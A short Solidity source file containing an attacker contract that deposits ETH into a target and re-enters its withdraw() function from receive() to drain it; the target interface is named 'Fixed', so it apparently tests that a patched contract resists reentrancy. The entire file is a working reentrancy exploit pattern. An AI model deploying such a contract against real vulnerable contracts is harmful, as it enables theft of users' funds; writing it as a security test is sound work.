// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IReentrancyFixed {
    function deposit() external payable;
    function withdraw() external;
}

contract ReentrancyAttackFixed {
    IReentrancyFixed public target;
    uint256 public attackAmount;

    constructor(address _target) {
        target = IReentrancyFixed(_target);
    }

    function attack() external payable {
        require(msg.value > 0, "Send ETH");

        attackAmount = msg.value;

        // Deposit attacker's ETH.
        target.deposit{value: msg.value}();

        // Start withdrawal.
        target.withdraw();
    }

    receive() external payable {
        // Try to re-enter the fixed contract.
        if (address(target).balance >= attackAmount) {
            target.withdraw();
        }
    }

    function getBalance() external view returns (uint256) {
        return address(this).balance;
    }
}
